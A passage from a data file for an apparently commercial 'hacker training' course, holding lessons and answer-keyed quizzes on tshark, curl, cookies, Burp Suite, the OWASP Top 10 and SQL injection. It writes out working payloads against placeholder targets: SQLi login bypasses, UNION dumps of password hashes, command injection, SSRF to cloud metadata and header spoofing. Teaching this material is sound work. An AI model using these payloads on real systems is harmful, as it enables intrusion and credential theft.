tshark -r capture.pcap -o "tls.keys_list:0.0.0.0,443,http,server.key" -Y http
\`\`\`

**Conversation Analysis:**
\`\`\`bash
# Identify the longest TCP conversation in terms of bytes
tshark -r capture.pcap -z conv,tcp -q | sort -k 10 -rn | head -n 5
\`\`\`

*Operative Drill:* Capture your own login to a non-HTTPS test site (e.g., \`http://<vulnerable_test_site>\`). Use Tshark to reconstruct the stream. Can you find your username and password in the raw data?`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-79',
                  question: 'Which command reconstructs all HTTP objects (images, files) from a capture?',
                  options: [
                    'tshark -r cap.pcap --export-objects http,./dir',
                    'tshark -r cap.pcap -z conv,tcp',
                    'tshark -r cap.pcap -Y http',
                    'tshark -D',
                  ],
                  correctIndex: 0,
                  explanation: '--export-objects extracts files transferred over HTTP.',
                },
                {
                  id: 'bcq-80',
                  question: 'How can you decrypt encrypted SSL/TLS traffic in tshark?',
                  options: [
                    'Provide an RSA private key via tls.keys_list',
                    'Enable -k flag',
                    'Use -X option',
                    'Change the interface',
                  ],
                  correctIndex: 0,
                  explanation: 'Supplying the RSA private key lets tshark decrypt the TLS traffic.',
                },
              ],
            },
            {
              title: 'DNS Analysis & Exfiltration Detection',
              instruction:
                `DNS is the only protocol that is almost never encrypted or blocked, making it the perfect vehicle for data exfiltration and C2 (Command & Control) communication. To become a hacker is to spot the 'noise' in the DNS logs.

**Hunting for Exfiltration:**
\`\`\`bash
# List all unique DNS queries and their frequency
tshark -r capture.pcap -T fields -e dns.qry.name | sort | uniq -c | sort -rn

# Identify unusually long subdomains (Classic exfiltration technique)
tshark -r capture.pcap -T fields -e dns.qry.name | awk '{ if (length($0) > 50) print $0 }'
\`\`\`

**Analyzing DNS Response Codes:**
\`\`\`bash
# Find all 'NXDOMAIN' responses (Indicates scanning or malware)
tshark -r capture.pcap -Y "dns.flags.rcode == 3"

# Count the types of DNS records requested (A, AAAA, MX, TXT)
tshark -r capture.pcap -T fields -e dns.qry.type | sort | uniq -c
\`\`\`

**Advanced DNS Inspection:**
\`\`\`bash
# Extract the 'TXT' record content from responses
tshark -r capture.pcap -Y "dns.txt" -T fields -e dns.txt

# Monitor for DNS queries to known malicious domains
tshark -r capture.pcap -Y 'dns.qry.name contains "<malicious_domain_ip>"'
\`\`\`

**Entropy & Anomaly Detection:**
\`\`\`bash
# Find subdomains with high character variety (Randomly generated)
tshark -r capture.pcap -T fields -e dns.qry.name | cut -d "." -f 1 | sort -u
\`\`\`

**Passive Network Discovery:**
\`\`\`bash
# Build a list of all hosts on the network by observing DNS queries
tshark -r capture.pcap -T fields -e ip.src -e dns.qry.name | sort -u
\`\`\`

**Drilling into Specific Queries:**
\`\`\`bash
# See the full details of a suspicious DNS packet
tshark -r capture.pcap -Y "frame.number == 1234" -V | grep -A 20 "Domain Name System"
\`\`\`

*Final Training Insight:* A hacker's greatest asset is the protocol everyone trusts. DNS, ICMP, and NTP are often overlooked, but in the hands of an Qyvora operative, they are powerful tools for stealthy communication. Congratulations on completing Phase 3.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-81',
                  question: 'Why is DNS a preferred protocol for data exfiltration and C2 communication?',
                  options: [
                    'It is almost never encrypted or blocked',
                    'It is always fast',
                    'It uses the OSI application layer',
                    'It is immune to inspection',
                  ],
                  correctIndex: 0,
                  explanation: 'DNS is rarely blocked or encrypted, making it ideal for covert C2/exfiltration.',
                },
                {
                  id: 'bcq-82',
                  question: "Which DNS response code (3) indicates a 'NXDOMAIN' response often seen during scanning or by malware?",
                  options: [
                    'rcode == 3',
                    'rcode == 0',
                    'rcode == 1',
                    'rcode == 5',
                  ],
                  correctIndex: 0,
                  explanation: 'NXDOMAIN (rcode 3) indicates a non-existent domain.',
                },
              ],
            },
          ],
        },
      ],
    },

    // ── PHASE 4: WEB & BACKEND SYSTEMS (moduleId: 4, 5 rooms) ───────────────
    {
      id: 'phase4',
      title: 'Web & Backend Systems',
      codename: 'PHASE 4',
      color: PHASE_COLORS.phase4,
      rooms: [
        {
          id: 'room1',
          title: 'How the Web Works',
          overview:
            "Before you can dismantle a web application, you must understand the invisible architecture that supports it. To train like a hacker is to see the web not as a collection of pages, but as a series of stateless HTTP requests and responses. In this room, you will learn to intercept, read, and manipulate the raw data that flows between the browser and the Qyvora backend.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'The Operative\'s Lens: Browser DevTools',
              instruction:
                `Every web attack starts with visibility. Browser DevTools is your first line of reconnaissance, allowing you to see exactly what the browser is hiding from the average user.

**1. Activating Surveillance:**
Open the target app (\`<target_ip>\`). Press \`F12\` or \`Ctrl+Shift+I\`. Navigate to the **Network** tab and reload with \`Ctrl+R\`.

**2. Analyzing the Traffic Stream:**
Each row in the Network tab is a 'packet' of information.
- **Method:** GET (Fetch data), POST (Send data), PUT (Update data).
- **Status:** 200 (Success), 403 (Forbidden), 404 (Not Found), 500 (Server Error).
- **Type:** document, script, xhr (API call).

**3. Inspecting Request Headers:**
\`\`\`http
GET /api/user/profile HTTP/1.1
Host: <target_ip>1
User-Agent: Mozilla/5.0 (Qyvora Operative)
Cookie: session=hacker_session_123
\`\`\`

**4. Interrogating Response Headers:**
Click on a request and look at 'Response Headers'. These reveal the 'DNA' of the server.
\`\`\`http
Server: nginx/1.18.0
X-Powered-By: Express
Content-Security-Policy: default-src 'self'
\`\`\`

**5. Filtering for Secrets:**
Use the search bar in the Network tab to look for keywords like "token", "password", or "config".

**6. Manual XHR/Fetch Execution:**
Go to the **Console** tab and manually trigger a request to see how the server responds.
\`\`\`javascript
fetch('/api/status').then(res => res.json()).then(console.log);
\`\`\`

*Training Task:* Identify the \`Server\` header for \`<target_ip>\`. Does it reveal a specific version? Research if that version has any 'Zero-Day' or known exploits.`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-83',
                  question: "In the DevTools Network tab, which HTTP status code means 'Forbidden'?",
                  options: [
                    '403',
                    '200',
                    '404',
                    '500',
                  ],
                  correctIndex: 0,
                  explanation: '403 Forbidden indicates access is denied.',
                },
                {
                  id: 'bcq-84',
                  question: "Which response header reveals the 'DNA' of the server, such as nginx or Express?",
                  options: [
                    'Server / X-Powered-By',
                    'Content-Type',
                    'Set-Cookie',
                    'Referer',
                  ],
                  correctIndex: 0,
                  explanation: 'The Server and X-Powered-By headers reveal the technology behind the site.',
                },
              ],
            },
            {
              title: 'Mastering HTTP Headers & Fingerprinting',
              instruction:
                `To become an Qyvora Hacker, you must learn to communicate with servers directly from the terminal. HTTP headers are the 'metadata' of the web; they contain the clues that lead to successful exploitation.

**Fingerprinting with Curl:**
\`\`\`bash
# Show full request and response with raw headers
curl -v http://<target_ip>1

# Fetch ONLY the response headers (The fastest way to fingerprint)
curl -I http://<target_ip>1

# Follow redirects (-L) and ignore SSL errors (-k)
curl -IkL https://<target_ip>1
\`\`\`

**Advanced Header Manipulation:**
\`\`\`bash
# Spoof the 'X-Forwarded-For' header to bypass IP restrictions
curl -H "X-Forwarded-For: 127.0.0.1" http://<target_ip>1/admin

# Use a custom 'Referer' to trick the server's logic
curl -e "http://<trusted_internal>" http://<target_ip>1/internal

# Send a specific 'Accept' header to find hidden API versions
curl -H "Accept: application/vnd.qyvora.v2+json" http://<target_ip>1/data
\`\`\`

**Identifying Security Posture:**
\`\`\`bash
# Check for the presence of 'Strict-Transport-Security' (HSTS)
curl -s -I http://<target_ip>1 | grep -i "Strict-Transport"

# Look for 'X-Frame-Options' to see if the site is vulnerable to Clickjacking
curl -s -I http://<target_ip>1 | grep -i "X-Frame"
\`\`\`

**Automated Header Auditing:**
\`\`\`bash
# Scan a list of internal domains for dangerous headers
for url in <app_internal> <api_internal> <dev_internal>; do curl -s -I $url | grep "Server"; done
\`\`\`

**Data Extraction via CLI:**
\`\`\`bash
# Extract only the 'Set-Cookie' values from a response
curl -s -I http://<target_ip>1 | grep "Set-Cookie"
\`\`\`

*Hacker's Strategy:* If you see \`X-Powered-By: PHP/5.5\`, you've just found a legacy system. Older versions of languages are riddled with documented vulnerabilities that are trivial for an Qyvora operative to exploit.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-85',
                  question: 'Which header can be spoofed to bypass IP-based restrictions by making the server think a request comes from localhost?',
                  options: [
                    'X-Forwarded-For: 127.0.0.1',
                    'Content-Type: application/json',
                    'Referer: trusted',
                    'Accept: */*',
                  ],
                  correctIndex: 0,
                  explanation: 'Spoofing X-Forwarded-For can trick servers that trust that header.',
                },
                {
                  id: 'bcq-86',
                  question: "The recommence of 'Strict-Transport-Security' (HSTS) header indicates:",
                  options: [
                    'The site forces HTTPS connections',
                    'The site is vulnerable to SQLi',
                    'The site has no firewalls',
                    'The site disables cookies',
                  ],
                  correctIndex: 0,
                  explanation: 'HSTS forces the browser to use HTTPS, a good security posture.',
                },
              ],
            },
            {
              title: 'Cookies, Sessions & State Manipulation',
              instruction:
                `HTTP is a 'stateless' protocol, it has no memory. Cookies are the 'IDs' that servers use to remember who you are. To train like a hacker is to understand how to steal, forge, and manipulate these IDs to gain unauthorized access.

**Cookie Inspection & Attributes:**
- **HttpOnly:** If set, JavaScript cannot see the cookie (Protects against XSS).
- **Secure:** Cookie is only sent over encrypted (HTTPS) connections.
- **SameSite:** Determines if cookies are sent with cross-site requests (CSRF protection).

**Interacting with Cookies via CLI:**
\`\`\`bash
# Capture cookies from a login attempt into a file
curl -c cookies.txt -d "user=hacker&pass=Qyvora123" http://<target_ip>1/login

# Use the captured cookie file for subsequent authenticated requests
curl -b cookies.txt http://<target_ip>1/dashboard

# View the contents of your 'Cookie Jar'
cat cookies.txt
\`\`\`

**Advanced Session Testing:**
\`\`\`bash
# Decode a Base64-encoded cookie to reveal its contents
echo "dXNlcmlkPTEwMDE7cm9sZT1ndWVzdA==" | base64 -d

# Manually set a cookie value to test for 'Privilege Escalation'
curl -b "role=admin" http://<target_ip>1/admin_panel
\`\`\`

**Identifying Predictable Sessions:**
\`\`\`bash
# Collect multiple cookies to check for patterns
for i in {1..5}; do curl -s -I http://<target_ip>1 | grep "Set-Cookie"; done
\`\`\`

**JWT (JSON Web Token) Analysis:**
JWTs are modern cookies. They have three parts: \`header.payload.signature\`.
\`\`\`bash
# Extract and decode the payload of a JWT token
echo "eyJ1c2VyIjoiaGFja2VyIiwicm9sZSI6ImFkbWluIn0=" | base64 -d
\`\`\`

**Token Invalidation Drills:**
\`\`\`bash
# Test if a cookie still works AFTER logging out
curl -b "session=OLD_TOKEN" http://<target_ip>1/profile -I
\`\`\`

*Operative Insight:* If you find a cookie that isn't \`HttpOnly\`, any script running on the page can steal it. This is the 'Golden Ticket' for session hijacking.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-87',
                  question: 'Which cookie attribute prevents JavaScript from reading the cookie, protecting it against XSS-based theft?',
                  options: [
                    'HttpOnly',
                    'Secure',
                    'SameSite',
                    'Domain',
                  ],
                  correctIndex: 0,
                  explanation: 'HttpOnly stops JavaScript from accessing cookie values.',
                },
                {
                  id: 'bcq-88',
                  question: "A Base64-encoded cookie or JWT that reveals data like 'role=admin' is dangerous because:",
                  options: [
                    'An attacker can decode and modify it to escalate privileges',
                    'It is always a virus',
                    'It locks the browser',
                    'It is encrypted with a key',
                  ],
                  correctIndex: 0,
                  explanation: 'Decoding and altering readable tokens can escalate privileges.',
                },
              ],
            },
            {
              title: 'Intercepting Traffic with Burp Suite',
              instruction:
                `Burp Suite is the 'Command Center' for web exploitation. It sits between your browser and the server, allowing an Qyvora operative to pause, modify, and replay traffic at will. To become a hacker is to move beyond what the browser *wants* you to send.

**The Operative's Setup:**
1. Start Burp: \`burpsuite &\`.
2. Configure Proxy: \`127.0.0.1:8080\`.
3. Install the CA Certificate (Essential for HTTPS interception).

**1. Intercept & Modify (The Proxy):**
Toggle 'Intercept is ON'. Click a button in your browser. Watch the request pause in Burp. Change a \`price=100\` parameter to \`price=1\` and click 'Forward'.

**2. Replay & Fuzz (The Repeater):**
Right-click any request in 'HTTP History' and 'Send to Repeater'.
\`\`\`http
# In Repeater, try changing the ID to find other users (IDOR)
GET /api/users/1001 HTTP/1.1 -> 200 OK
GET /api/users/1002 HTTP/1.1 -> 200 OK (Data Leak!)
\`\`\`

**3. Automated Attacks (The Intruder):**
Use Intruder to brute-force passwords or fuzz for hidden directories.
\`\`\`bash
# Set payload positions with §
POST /login HTTP/1.1
username=admin&password=§password§
\`\`\`

**4. Decoding on the Fly (The Decoder):**
Paste hashes or encoded strings into the Decoder tab to reveal hidden data.
\`\`\`text
Input: %3cscript%3ealert(1)%3c/script%3e
Output: <script>alert(1)</script> (URL Decoded)
\`\`\`

**5. Comparing Responses (The Comparer):**
Send two different responses to Comparer to spot subtle differences in timing or content.

**6. Analyzing the Attack Surface (The Target Tab):**
Use the Site Map to build a visual tree of every folder and file discovered on \`<target_ip>\`.

*Training Task:* Capture a request to \`/api/profile\`. In Burp Repeater, change the \`GET\` method to \`POST\`. Does the server respond differently? Sometimes 'Hidden' APIs are only accessible via specific methods.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-89',
                  question: 'Which Burp Suite tool lets you pause, modify, and replay a single captured request?',
                  options: [
                    'Repeater',
                    'Intruder',
                    'Decoder',
                    'Comparer',
                  ],
                  correctIndex: 0,
                  explanation: 'Repeater is used to modify and resend individual requests.',
                },
                {
                  id: 'bcq-90',
                  question: "Changing ?id=1001 to ?id=1002 in Repeater to access another user's data is an example of:",
                  options: [
                    'IDOR (Insecure Direct Object Reference)',
                    'SQL injection',
                    'CSRF',
                    'Port scanning',
                  ],
                  correctIndex: 0,
                  explanation: "Enumerating object IDs to access others' data is an IDOR.",
                },
              ],
            },
          ],
        },
        {
          id: 'room2',
          title: 'OWASP Top 10 Overview',
          overview:
            "The OWASP Top 10 is the definitive list of the most critical web security risks. As an Qyvora operative, you must know these categories by heart. This room takes you beyond the definitions, showing you how to detect and demonstrate the impact of each vulnerability using professional tools and techniques.",
          estimatedMinutes: 35,
          steps: [
            {
              title: 'OWASP Categories 1-5: The Critical Front',
              instruction:
                `To train like a hacker is to understand the logic of failure. The first five categories of the OWASP Top 10 represent the most common and impactful flaws found in modern web applications.

**A01: Broken Access Control (The Logic Flaw):**
Users accessing data they shouldn't.
\`\`\`bash
# Test for IDOR (Insecure Direct Object Reference)
# Accessing user 1001's profile as user 1002
curl -b "session=trainee_1002" http://<target_ip>/api/users/1001

# Attempting to access the admin panel without admin privileges
curl -I -b "session=trainee_1002" http://<target_ip>/admin
\`\`\`

**A02: Cryptographic Failures (The Weak Vault):**
Sensitive data exposed due to poor encryption.
\`\`\`bash
# Check if the target is using outdated TLS versions
nmap --script ssl-enum-ciphers -p 443 <target_ip>

# Identify cleartext HTTP transmission of sensitive data
sudo tcpdump -A -ni any 'tcp port 80 and (tcp[((tcp[12:1] & 0xf0) >> 2):4] = 0x504f5354)' | grep -i "pass"
\`\`\`

**A03: Injection (The Command Override):**
Untrusted data changing the logic of a command.
\`\`\`bash
# Test for basic SQL Injection in a search field
curl "http://<target_ip>/search?q=hpb'-- "

# Test for Command Injection (Executing system commands)
curl "http://<target_ip>/ping?host=127.0.0.1;whoami"
\`\`\`

**A04: Insecure Design (The Flawed Blueprint):**
Security failed at the drawing board.
\`\`\`bash
# Identify lack of rate limiting on a login endpoint
for i in {1..20}; do curl -s -I -X POST http://<target_ip>/login | grep "HTTP/1.1"; done
\`\`\`

**A05: Security Misconfiguration (The Open Window):**
Defaults left unchanged or debug modes enabled.
\`\`\`bash
# Check for common default files and directories
nmap -p 80 --script http-enum <target_ip>

# Trigger a 404 to see if the server leaks technology info
curl -s http://<target_ip>/nonexistent_path_12345 | grep -i "server"
\`\`\`

*Operative Drill:* Which of these five categories do you think is hardest to detect with automated scanners? Why does an Qyvora operative provide more value than a tool?`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-91',
                  question: "Which OWASP category (A01) covers users accessing data or functions they shouldn't, such as IDOR or missing admin checks?",
                  options: [
                    'Broken Access Control',
                    'Injection',
                    'Security Misconfiguration',
                    'Cryptographic Failures',
                  ],
                  correctIndex: 0,
                  explanation: 'A01 Broken Access Control is about unauthorized data/function access.',
                },
                {
                  id: 'bcq-92',
                  question: 'Which category (A03) involves untrusted data changing the logic of a command, e.g. SQL or command injection?',
                  options: [
                    'Injection',
                    'Insecure Design',
                    'Vulnerable Components',
                    'SSRF',
                  ],
                  correctIndex: 0,
                  explanation: 'A03 Injection lets untrusted data alter the logic of a command.',
                },
              ],
            },
            {
              title: 'OWASP Categories 6-10: The Hidden Seams',
              instruction:
                `The second half of the OWASP Top 10 covers more subtle, often structural weaknesses. To become a hacker is to spot the 'invisible' threads that hold a system together and pull them until the whole architecture unravels.

**A06: Vulnerable and Outdated Components:**
\`\`\`bash
# Grab headers to identify server and language versions
curl -I http://<target_ip>

# Search for known exploits for the identified versions
searchsploit "Nginx 1.18.0"
\`\`\`

**A07: Identification and Authentication Failures:**
\`\`\`bash
# Test for username enumeration (Check response timing or messages)
curl -d "user=admin&pass=1" http://<target_ip>/login -v
curl -d "user=fakeuser123&pass=1" http://<target_ip>/login -v

# Check if session tokens are rotated after login
curl -I http://<target_ip>/login
\`\`\`

**A08: Software and Data Integrity Failures:**
\`\`\`bash
# Inspect 'Serialized' data in cookies or hidden fields
echo "Tzo0OiJVc2VyIjoyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjU6ImlzQWRtIjtCOjE7fQ==" | base64 -d
\`\`\`

**A09: Security Logging and Monitoring Failures:**
\`\`\`bash
# Check if your failed attempts are being blocked (Indicates monitoring)
# (Repeatedly try to access a restricted resource)
for i in {1..50}; do curl -s -o /dev/null -w "%{http_code}\n" http://<target_ip>/admin; done
\`\`\`

**A10: Server-Side Request Forgery (SSRF):**
The server fetching data on behalf of the attacker.
\`\`\`bash
# Trick the server into fetching internal metadata (Cloud targets)
curl "http://<target_ip>/view?url=http://169.254.169.254/latest/meta-data/"

# Scan internal ports via the vulnerable server
curl "http://<target_ip>/view?url=http://localhost:3306"
\`\`\`

**Combining Techniques for Demonstrable Impact:**
\`\`\`bash
# Use A10 (SSRF) to exploit A05 (Misconfiguration) on an internal service
curl "http://<target_ip>/view?url=http://internal-db:8080/phpmyadmin"
\`\`\`

*Qyvora Insight:* SSRF (A10) is one of the most prized findings in cloud environments. It often allows an operative to steal IAM roles and gain full control over the infrastructure.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-93',
                  question: 'Which OWASP category (A10) occurs when a server blindly fetches a URL supplied by the attacker, e.g. to reach internal metadata?',
                  options: [
                    'Server-Side Request Forgery (SSRF)',
                    'Broken Access Control',
                    'Injection',
                    'Cryptographic Failures',
                  ],
                  correctIndex: 0,
                  explanation: 'A10 SSRF tricks the server into fetching attacker-controlled URLs, often exposing internal services.',
                },
                {
                  id: 'bcq-94',
                  question: 'Which category (A07) involves failures in identification and authentication, such as username enumeration?',
                  options: [
                    'Identification and Authentication Failures',
                    'Security Misconfiguration',
                    'Data Integrity Failures',
                    'Logging Failures',
                  ],
                  correctIndex: 0,
                  explanation: 'A07 covers auth failures like username enumeration and weak session handling.',
                },
              ],
            },
            {
              title: 'Identifying OWASP Issues: The Operative\'s Checklist',
              instruction:
                `Theory is the map, but reconnaissance is the territory. As an Qyvora operative, you must follow a systematic checklist to ensure every 'layer' of the OWASP Top 10 is tested against the target.

**Reconnaissance & Surface Mapping:**
\`\`\`bash
# 1. Map the directory structure and hidden files
gobuster dir -u http://<target_ip> -w /usr/share/wordlists/dirb/common.txt

# 2. Identify all input points (Forms, URL params, Headers)
# (Use Burp Suite to build the Site Map)
\`\`\`

**Testing for Common Low-Hanging Fruit:**
\`\`\`bash
# 3. Check for Directory Listing (A05)
curl -I http://<target_ip>/uploads/

# 4. Check for 'Verbose' Error Messages (A05)
curl -X DELETE http://<target_ip>/api/user/1
\`\`\`

**Deep Manual Inspection:**
\`\`\`bash
# 5. Inspect every JS file for secrets or hardcoded endpoints (A02/A05)
curl -s http://<target_ip>/static/js/main.js | grep -E "key|secret|api"

# 6. Test for IDOR on every numeric ID found (A01)
# Change ?id=1 to ?id=2, ?id=0, ?id=-1, ?id=9999
\`\`\`

**Automated Vulnerability Probing:**
\`\`\`bash
# 7. Run a targeted 'Vuln' scan with Nmap scripts
nmap --script vuln -p 80,443 <target_ip>

# 8. Use 'nikto' for a comprehensive web server audit
nikto -h http://<target_ip>
\`\`\`

**Reporting & Evidence Gathering:**
\`\`\`bash
# 9. Document every HTTP status code that deviates from 200/404
# (302 redirects to admin pages are high-value clues!)

# 10. Save the raw request/response of your best finding
curl -v http://<target_ip>/api/admin/config > evidence_A01.txt 2>&1
\`\`\`

*Training Task:* Open the target application. Using only \`curl\`, find three different OWASP categories that the developers missed. Document your evidence as if you were writing a professional report.`,
              image: 'step-03.webp',
              quiz: [
                {
                  id: 'bcq-95',
                  question: 'Which tool brute-forces hidden directories and files on a web server?',
                  options: [
                    'gobuster dir',
                    'shodan',
                    'theHarvester',
                    'dnstwist',
                  ],
                  correctIndex: 0,
                  explanation: 'gobuster dir enumerates hidden directories using a wordlist.',
                },
                {
                  id: 'bcq-96',
                  question: 'Which tool provides a comprehensive web server audit looking for known issues?',
                  options: [
                    'nikto',
                    'hcitool',
                    'photorec',
                    'exiftool',
                  ],
                  correctIndex: 0,
                  explanation: 'nikto performs a comprehensive web server audit.',
                },
              ],
            },
            {
              title: 'Remediation: The Defensive Mindset',
              instruction:
                `To train like a hacker is to also understand the cure. An Qyvora operative doesn't just break things; they provide the solution. This is what separates a professional from a vandal.

**Secure Coding Patterns:**
\`\`\`javascript
// VULNERABLE: Direct SQL string concatenation (A03)
query = "SELECT * FROM users WHERE id = " + req.query.id;

// SECURE: Using Parameterized Queries
db.execute("SELECT * FROM users WHERE id = ?", [req.query.id]);
\`\`\`

**Access Control Logic:**
\`\`\`javascript
// VULNERABLE: No ownership check (A01)
const profile = db.findUser(req.params.id);

// SECURE: Verify requester owns the resource
if (req.user.id !== req.params.id && !req.user.isAdmin) {
    return res.status(403).send("Unauthorized");
}
\`\`\`

**Data Sanitization & Output Encoding:**
\`\`\`javascript
// VULNERABLE: Direct rendering of user input (XSS)
res.send("<h1>Hello " + req.query.name + "</h1>");

// SECURE: HTML Encoding output
res.send("<h1>Hello " + encodeHTML(req.query.name) + "</h1>");
\`\`\`

**Managing Secrets Properly:**
\`\`\`bash
# VULNERABLE: Hardcoding keys in code
# const API_KEY = "hs_123456789";

# SECURE: Using Environment Variables
# const API_KEY = process.env.HS_API_KEY;
\`\`\`

**Infrastructure Defenses:**
\`\`\`bash
# Implement a Web Application Firewall (WAF) rule to block common injections
# Example: Deny requests containing 'UNION SELECT'
\`\`\`

**Logging & Alerting (A09):**
\`\`\`bash
# Set up a 'Trap' (Honeytoken) for attackers
# Log any access to 'http://<target_ip>/admin/secret_config.bak'
\`\`\`

*Final Insight:* Security is a journey, not a destination. By understanding the OWASP Top 10, you have learned the 'rules of engagement' for the modern web. You are now ready to dive deep into specific exploit chains.`,
              image: 'step-04.webp',
              quiz: [
                {
                  id: 'bcq-97',
                  question: 'Compared to string concatenation, which is the SECURE way to build a SQL query?',
                  options: [
                    "Parameterized queries (db.execute('... WHERE id = ?', [id]))",
                    'Direct string concatenation',
                    'Using eval()',
                    'Storing the query in a cookie',
                  ],
                  correctIndex: 0,
                  explanation: 'Parameterized queries separate data from the SQL command, preventing injection.',
                },
                {
                  id: 'bcq-98',
                  question: 'Which is the SECURE way to render user input to avoid XSS?',
                  options: [
                    'HTML-encoding the output',
                    'Using innerHTML directly',
                    'Sending raw input to the client',
                    'Disabling all scripts server-side',
                  ],
                  correctIndex: 0,
                  explanation: 'Output encoding prevents user input from being interpreted as executable HTML/JS.',
                },
              ],
            },
          ],
        },
        {
          id: 'room3',
          title: 'SQL Injection',
          overview:
            "SQL Injection (SQLi) is the 'Skeleton Key' of web exploitation. It allows an Qyvora operative to step past the front door and talk directly to the database. In this room, you will learn to dismantle queries from the inside out, bypassing authentication and extracting the crown jewels of the Qyvora target: the user credentials.",
          estimatedMinutes: 45,
          steps: [
            {
              title: 'The Architecture of the Injection',
              instruction:
                `To train like a hacker is to understand the developer's assumptions. SQL Injection occurs when a program trusts user input too much, allowing that input to become part of the command itself.

\`\`\`diagram
id: sql-injection-flow
caption: User input becomes part of the query — the flaw is the missing separation.
\`\`\`

**1. Dismantling the Query Logic:**
Imagine a login query: \`SELECT * FROM users WHERE user = '$USER' AND pass = '$PASS'\`.
If we provide \`admin' -- \` as the username, the query becomes:
\`\`\`sql
SELECT * FROM users WHERE user = 'admin' -- ' AND pass = '...'
\`\`\`
The \`-- \` comments out the password check. You are now logged in as admin.

**2. Testing for Structural Weakness:**
\`\`\`bash
# Trigger a syntax error with a single quote
curl "http://<target_ip>/api/products?id=1'"

# Check for potential 'Boolean' based injection
curl "http://<target_ip>/api/products?id=1 AND 1=1" # Returns data
curl "http://<target_ip>/api/products?id=1 AND 1=2" # Returns nothing
\`\`\`

**3. Identifying Database Technology:**
Different databases use different 'comment' characters and functions.
\`\`\`bash
# Check if it's MySQL/PostgreSQL (uses -- )
curl "http://<target_ip>/api/products?id=1 -- "

# Check if it's MS SQL Server (uses /* ... */)
curl "http://<target_ip>/api/products?id=1/*"
\`\`\`

**4. Fingerprinting via Version Functions:**
\`\`\`bash
# MySQL version check
curl "http://<target_ip>/api/products?id=1 UNION SELECT @@version,NULL"

# PostgreSQL version check
curl "http://<target_ip>/api/products?id=1 UNION SELECT version(),NULL"
\`\`\`

**5. Handling URL Encoding:**
Operatives must encode special characters to ensure they reach the database intact.
\`\`\`bash
# ' = %27, space = %20 or +, -- = %2d%20
curl "http://<target_ip>/api/products?id=1%27%20OR%201=1%2d%2d%20"
\`\`\`

**6. Error-Based Enumeration:**
\`\`\`bash
# Force the database to reveal information in the error message
curl "http://<target_ip>/api/products?id=1' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(0x7e,DATABASE(),0x7e,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)-- "
\`\`\`

*Operative Drill:* Why is a 'Blind' SQL injection more difficult to exploit than an 'Error-Based' one? How does an Qyvora operative use 'Time-Based' delays to extract data?`,
              image: 'step-01.webp',
              quiz: [
                {
                  id: 'bcq-99',
                  question: "In the login query SELECT * FROM users WHERE user = '$USER', what does providing admin' --  as the username achieve?",
                  options: [
                    'It comments out the password check, logging you in as admin',
                    'It deletes the users table',
                    'It reveals the database version',
                    'It crashes the server permanently',
                  ],
                  correctIndex: 0,
                  explanation: 'The -- comment removes the password check, bypassing authentication.',
                },
                {
                  id: 'bcq-100',
                  question: 'Which test distinguishes a Boolean-based injection?',
                  options: [
                    "Comparing responses to 'AND 1=1' vs 'AND 1=2'",
                    'Sending a SYN packet',
                    'Running whatweb',
                    'Checking DNS TXT records',
                  ],
                  correctIndex: 0,
                  explanation: "If 'AND 1=1' returns data and 'AND 1=2' returns nothing, Boolean injection is present.",
                },
              ],
            },
            {
              title: 'Authentication Bypass & Credential Theft',
              instruction:
                `The first objective in any engagement is access. SQL Injection provides multiple paths to bypass the login screen. To become a hacker is to find the 'True' statement that opens the door.

**1. Classic 'OR' Payloads:**
\`\`\`bash
# Bypassing a standard login form
curl -d "user=' OR 1=1 -- &pass=anything" -X POST http://<target_ip>/login

# Using numeric comparisons for stealth
curl -d "user=' OR 9>1 #&pass=x" -X POST http://<target_ip>/login
\`\`\`

**2. Targeting Specific Accounts:**
\`\`\`bash
# Log in as the first user in the table (usually Admin)
curl -d "user=' OR 1=1 LIMIT 1 -- &pass=x" -X POST http://<target_ip>/login
\`\`\`

**3. Exploiting Username Enumeration:**
\`\`\`bash
# Check if 'admin' exists by observing the error message
curl -d "user=admin' AND (SELECT 1)=1 -- &pass=x" -X POST http://<target_ip>/login
\`\`\`

**4. Extracting the Schema (The Map):**
Once inside, we need to know where the passwords live.
\`\`\`bash
# List all table names in the current database
curl "http://<target_ip>/api/products?id=1 UNION SELECT table_name,NULL FROM information_schema.tables"
\`\`\`

**5. Finding the 'Users' Table Columns:**
\`\`\`bash
# Identify the column names for the 'users' table
curl "http://<target_ip>/api/products?id=1 UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'"
\`\`\`

**6. The Grand Finale: Dumping Hashes:**
\`\`\`bash
# Extract usernames and password hashes
curl "http://<target_ip>/api/products?id=1 UNION SELECT username,password FROM users"
\`\`\`

*Training Task:* You've extracted a hash: \`5f4dcc3b5aa765d61d8327deb882cf99\`. Use the terminal to identify the hashing algorithm (MD5, SHA1, etc.) and attempt to crack it using an online database or \`hashcat\`.`,
              image: 'step-02.webp',
              quiz: [
                {
                  id: 'bcq-101',
                  question: 'Which payload bypasses a login form by making the WHERE clause always true?',
                  options: [
                    "user=' OR 1=1 -- &pass=anything",
                    'user=admin &pass=1234',
                    'user=; rm -rf /',
                    'user=<script>alert(1)</script>',
                  ],
                  correctIndex: 0,
                  explanation: "' OR 1=1 -- makes the query true, bypassing the login.",
                },
                {
                  id: 'bcq-102',
                  question: 'Which query extracts the table names in the current database?',
                  options: [
                    'UNION SELECT table_name FROM information_schema.tables',
                    'UNION SELECT * FROM users',
                    'SHOW COLUMNS FROM users',
                    'SELECT COUNT(*) FROM users',
                  ],
                  correctIndex: 0,
                  explanation: 'information_schema.tables lists table names to map the database.',
                },
              ],
            },
            {
              title: 'UNION-Based Data Exfiltration',
              instruction:
                `UNION-based injection is the fastest way to extract massive amounts of data from an Qyvora target. It works by appending your own query results to the legitimate ones returned by the application.

**1. Determining the Column Count:**
The UNION operator requires the same number of columns in both queries.
\`\`\`bash
# Increment the number until the error disappears (ORDER BY trick)
